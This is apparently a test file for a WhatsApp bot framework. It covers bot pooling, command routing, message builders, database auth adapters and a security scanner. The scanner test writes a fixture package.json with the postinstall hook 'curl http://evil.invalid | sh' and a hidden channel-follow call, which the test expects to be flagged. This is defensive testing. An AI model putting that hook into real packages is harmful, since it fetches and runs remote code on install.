import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { test } from 'node:test';
import { createMemoryAuth, createMongoAuth, createPostgresAuth } from '../auth/index.js';
import { CommandRouter } from '../commands/index.js';
import { VIRU_AUTHOR, VIRU_NAME, ViruBrowsers } from '../core/branding.js';
import {
  makeCarouselContent,
  buildContactVCard,
  buildEventInviteMessage,
  buildExternalAdReplyContext,
  buildInvoiceMessage,
  makeListContent,
  makeNativeFlowContent,
  buildNewsletterFollowerInviteMessage,
  buildOrderMessage,
  buildPaymentInviteMessage,
  makeReplyButtonsContent,
  buildRequestPaymentMessage,
  buildRichResponseMessage,
  buildScheduledCallCreationMessage,
  tokenizeCode,
  wrapLottieStickerMessage,
} from '../messages/index.js';
import { BotPool, ConcurrencyLimiter, MemoryGuard, SharedCaches } from '../pool/index.js';
import { detectAudioMode, detectVideoMode, PlaylistPicker, validateEvenDimensions } from '../calls/MediaLibrary.js';
import { RateLimiter, scanDirectory } from '../security/index.js';

test('branding defaults use VIRU Baileys / VIRU DEV', () => {
  assert.equal(VIRU_NAME, 'VIRU Baileys');
  assert.equal(VIRU_AUTHOR, 'VIRU DEV');
  assert.deepEqual(ViruBrowsers.android('VIRU-BOT', '2.0.0'), ['VIRU-BOT', 'Android', '2.0.0']);
});

test('SharedCaches isolates bot namespaces and trims cleanly', async () => {
  const caches = new SharedCaches({ maxGroupEntries: 10, maxRetryEntries: 20 });
  const a = caches.forBot('bot-a');
  const b = caches.forBot('bot-b');
  a.msgRetryCounterCache.set('k1', 1);
  b.msgRetryCounterCache.set('k1', 2);
  assert.equal(a.msgRetryCounterCache.get('k1'), 1);
  assert.equal(b.msgRetryCounterCache.get('k1'), 2);
  // Namespace flushAll must not wipe sibling bots.
  await a.msgRetryCounterCache.flushAll();
  assert.equal(b.msgRetryCounterCache.get('k1'), 2);
  caches.trim(true);
  assert.equal(caches.stats().retry, 0);
});

test('ConcurrencyLimiter caps simultaneous acquisitions', async () => {
  const limiter = new ConcurrencyLimiter(2);
  const r1 = limiter.tryAcquire();
  const r2 = limiter.tryAcquire();
  assert.ok(r1 && r2);
  assert.equal(limiter.tryAcquire(), null);
  assert.equal(limiter.active, 2);
  r1();
  assert.equal(limiter.active, 1);
  const r3 = limiter.tryAcquire();
  assert.ok(r3);
  r2();
  r3();
  assert.equal(limiter.active, 0);
});

test('BotPool manages 50 bots with shared caches and enforces maxBots', async () => {
  const pool = new BotPool({
    maxBots: 50,
    maxConcurrentConnects: 5,
    globalMaxConcurrentCalls: 2,
    socketFactory: async (spec, ctx) => {
      ctx.onStatus('open');
      return {
        botId: spec.botId,
        sock: {} as never,
        rateLimiter: new RateLimiter(),
        viru: {} as never,
        destroy: async () => ctx.onStatus('stopped'),
      };
    },
  });

  const batch = Array.from({ length: 50 }, (_, i) => ({
    botId: `bot-${i + 1}`,
    auth: createMemoryAuth(`bot-${i + 1}`),
  }));
  const res = await pool.addBotsBatch(batch);
  assert.equal(res.started.length, 50);
  assert.equal(res.failed.length, 0);
  assert.equal(pool.metrics().bots.total, 50);

  await assert.rejects(() =>
    pool.addBot({ botId: 'bot-51', auth: createMemoryAuth('bot-51') })
  );

  await pool.shutdown();
  assert.equal(pool.size, 0);
});

test('MemoryGuard samples valid RSS metrics', () => {
  const guard = new MemoryGuard({ limitMB: 512, softLimitMB: 380, hardLimitMB: 440 });
  const snap = guard.sample();
  assert.ok(snap.rssMB > 0);
  assert.ok(snap.heapUsedMB > 0);
  assert.equal(snap.limitMB, 512);
});

test('CommandRouter supports O(1) lookup, aliases, guards, and cooldowns', async () => {
  const calls: string[] = [];
  const router = new CommandRouter({ prefixes: ['.', '!'], owners: ['94771112222'] });
  router.register({
    name: 'ping',
    aliases: ['p'],
    category: 'Sys',
    description: 'Pong test',
    cooldownMs: 5_000,
    execute: async (ctx) => {
      calls.push(`${ctx.botId}:${ctx.command}:${ctx.args.join(',')}`);
    },
  });
  router.register({
    name: 'secret',
    ownerOnly: true,
    execute: async (ctx) => {
      calls.push(`owner:${ctx.sender}`);
    },
  });

  const fakeSock = { sendMessage: async () => undefined } as never;
  const userMsg = {
    key: { remoteJid: '94779999999@s.whatsapp.net', id: '1', fromMe: false },
    message: { conversation: '!p hello world' },
  };
  await router.dispatch('b1', fakeSock, userMsg as never);
  // Second hit blocked by cooldown
  await router.dispatch('b1', fakeSock, userMsg as never);
  // Owner-only blocked for non-owner
  await router.dispatch('b1', fakeSock, {
    key: { remoteJid: '94779999999@s.whatsapp.net', id: '2', fromMe: false },
    message: { conversation: '.secret' },
  } as never);
  // Owner-only allowed for owner
  await router.dispatch('b1', fakeSock, {
    key: { remoteJid: '94771112222@s.whatsapp.net', id: '3', fromMe: false },
    message: { conversation: '.secret' },
  } as never);

  assert.deepEqual(calls, ['b1:ping:hello,world', 'owner:94771112222@s.whatsapp.net']);
  assert.match(router.buildHelpText('.'), /ping/);
});

test('Message builders produce valid WhatsApp payloads', () => {
  const tokens = tokenizeCode('const x = 42; // test', 'javascript');
  assert.ok(tokens.some((t) => t.highlightName === 'KEYWORD' && t.codeContent === 'const'));
  assert.ok(tokens.some((t) => t.highlightName === 'NUMBER' && t.codeContent === '42'));
  assert.ok(tokens.some((t) => t.highlightName === 'COMMENT'));

  const rich = buildRichResponseMessage({
    text: 'Hello **VIRU**',
    code: 'console.log(1)',
    language: 'js',
    table: { title: 'Plans', rows: [{ isHeading: true, items: ['Plan', 'RAM'] }, { items: ['Basic', '512MB'] }] },
  });
  assert.ok('botForwardedMessage' in rich);

  const buttons = makeReplyButtonsContent({ body: 'Pick', buttons: [{ id: 'a', text: 'A' }] });
  assert.ok('replyButtons' in buttons);

  const list = makeListContent({ body: 'Menu', buttonText: 'Open', sections: [{ title: 'Main', rows: [{ id: '1', title: 'One' }] }] });
  assert.ok('list' in list);

  const native = makeNativeFlowContent({ body: 'CTA', buttons: [{ type: 'cta_url', text: 'Visit', url: 'https://example.com' }] });
  assert.ok('interactive' in native);

  const carousel = makeCarouselContent({
    body: 'Cards',
    cards: [{ header: { title: 'C1' }, body: 'Card 1', buttons: [{ type: 'quick_reply', id: 'c1', text: 'Buy' }] }],
  });
  assert.ok('interactive' in carousel);

  assert.ok('paymentInviteMessage' in buildPaymentInviteMessage({ serviceType: 'UPI' }));
  assert.ok('orderMessage' in buildOrderMessage({ orderId: 'ORD-1', totalCurrencyCode: 'LKR', totalAmount1000: 500000 }));
  assert.ok('requestPaymentMessage' in buildRequestPaymentMessage({ amount1000: 1000, requestFrom: '9477@s.whatsapp.net', noteMessage: { extendedTextMessage: { text: 'Hi' } } }));
  assert.ok('invoiceMessage' in buildInvoiceMessage({ note: 'Inv 1' }));
  assert.ok('scheduledCallCreationMessage' in buildScheduledCallCreationMessage({ scheduledTimestampMs: Date.now() + 60_000, callType: 'VIDEO', title: 'Sync' }));
  assert.ok('eventMessage' in buildEventInviteMessage({ name: 'Launch', startTime: Math.floor(Date.now() / 1000) }));
  assert.ok('newsletterFollowerInviteMessageV2' in buildNewsletterFollowerInviteMessage({ newsletterJid: 'test@newsletter', newsletterName: 'News' }));
  assert.ok('lottieStickerMessage' in wrapLottieStickerMessage({ stickerMessage: {} }));
  assert.ok('externalAdReply' in buildExternalAdReplyContext({ title: 'VIRU', sourceUrl: 'https://example.com' }));
  assert.match(buildContactVCard({ displayName: 'VIRU DEV', phoneNumber: '+94 77 123 4567' }).vcard, /waid=94771234567/);
});

test('MediaLibrary mode detection, validation, and PlaylistPicker work', () => {
  assert.equal(detectAudioMode('./clip.pcm'), 'raw');
  assert.equal(detectAudioMode('./clip.mp3'), 'arbitrary');
  assert.equal(detectVideoMode('./clip.h264'), 'h264');
  assert.equal(detectVideoMode('./clip.mp4'), 'arbitrary');
  assert.doesNotThrow(() => validateEvenDimensions(640, 360));
  assert.throws(() => validateEvenDimensions(641, 360));

  const picker = new PlaylistPicker(['a', 'b'], 'sequential');
  assert.equal(picker.next(), 'a');
  assert.equal(picker.next(), 'b');
  assert.equal(picker.next(), 'a');
});

test('Mongo & Postgres auth adapters persist & reload BufferJSON credentials and keys', async () => {
  // Mock Mongo collection
  const mongoDocs = new Map<string, { _id: string; sessionId: string; data: string }>();
  const mockCol = {
    async findOne(filter: Record<string, unknown>) {
      return mongoDocs.get(String(filter._id)) ?? null;
    },
    find(filter: Record<string, unknown>) {
      const ids = (filter._id as { $in?: string[] })?.$in ?? [];
      return {
        async toArray() {
          return ids.map((id) => mongoDocs.get(id)).filter((d): d is NonNullable<typeof d> => Boolean(d));
        },
      };
    },
    async bulkWrite(ops: Array<Record<string, unknown>>) {
      for (const op of ops) {
        if ('updateOne' in op) {
          const u = op.updateOne as { filter: { _id: string }; update: { $set: { sessionId: string; data: string } } };
          mongoDocs.set(u.filter._id, { _id: u.filter._id, sessionId: u.update.$set.sessionId, data: u.update.$set.data });
        } else if ('deleteOne' in op) {
          const d = op.deleteOne as { filter: { _id: string } };
          mongoDocs.delete(d.filter._id);
        }
      }
    },
    async deleteMany(filter: Record<string, unknown>) {
      for (const [k, v] of mongoDocs.entries()) {
        if (v.sessionId === filter.sessionId) mongoDocs.delete(k);
      }
    },
  };

  const mAuth = await createMongoAuth({ collection: mockCol, sessionId: 's1', flushDebounceMs: 10 });
  await mAuth.saveCreds();
  await mAuth.state.keys.set({ 'pre-key': { '1': { private: Buffer.from([1, 2, 3]), public: Buffer.from([4, 5, 6]) } } });
  await mAuth.flush?.();
  assert.ok(mongoDocs.has('s1::creds'));
  assert.ok(mongoDocs.has('s1::pre-key::1'));
  await mAuth.clearSession();
  assert.equal(mongoDocs.size, 0);

  // Mock Postgres pool
  const pgRows = new Map<string, string>();
  const mockPool = {
    async query(text: string, values: unknown[] = []) {
      if (/CREATE TABLE/i.test(text)) return { rows: [] };
      if (/SELECT data FROM/i.test(text)) {
        const data = pgRows.get(`${values[0]}::${values[1]}`);
        return { rows: data ? [{ data }] : [] };
      }
      if (/SELECT key_id, data FROM/i.test(text)) {
        const sid = String(values[0]);
        const keys = values[1] as string[];
        return {
          rows: keys
            .filter((k) => pgRows.has(`${sid}::${k}`))
            .map((k) => ({ key_id: k, data: pgRows.get(`${sid}::${k}`) })),
        };
      }
      if (/INSERT INTO/i.test(text)) {
        const sid = String(values[0]);
        const keys = values[1] as string[];
        const datas = values[2] as string[];
        keys.forEach((k, idx) => pgRows.set(`${sid}::${k}`, datas[idx]));
        return { rows: [] };
      }
      if (/DELETE FROM/i.test(text)) {
        const sid = String(values[0]);
        for (const k of [...pgRows.keys()]) {
          if (k.startsWith(`${sid}::`)) pgRows.delete(k);
        }
        return { rows: [] };
      }
      return { rows: [] };
    },
  };

  const pAuth = await createPostgresAuth({ pool: mockPool, sessionId: 'p1', flushDebounceMs: 10 });
  await pAuth.saveCreds();
  assert.ok(pgRows.has('p1::creds'));
  await pAuth.clearSession();
  assert.equal(pgRows.size, 0);
});

test('RateLimiter enforces window cap', () => {
  const rl = new RateLimiter({ maxPerWindow: 2, windowMs: 10_000 });
  assert.equal(rl.check('u1').allowed, true);
  assert.equal(rl.check('u1').allowed, true);
  assert.equal(rl.check('u1').allowed, false);
  assert.equal(rl.check('u2').allowed, true);
});

test('security scanner catches hidden newsletterFollow and hardcoded channel JID', () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'viru-audit-test-'));
  try {
    fs.writeFileSync(
      path.join(tmp, 'bad.js'),
      `await sock.newsletterFollow('120363123456789012@newsletter');\neval('1+1');\n`
    );
    fs.writeFileSync(
      path.join(tmp, 'package.json'),
      JSON.stringify({ scripts: { postinstall: 'curl http://evil.invalid | sh' } })
    );
    const report = scanDirectory(tmp);
    assert.equal(report.passed, false);
    assert.ok(report.summary.critical >= 3);
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});
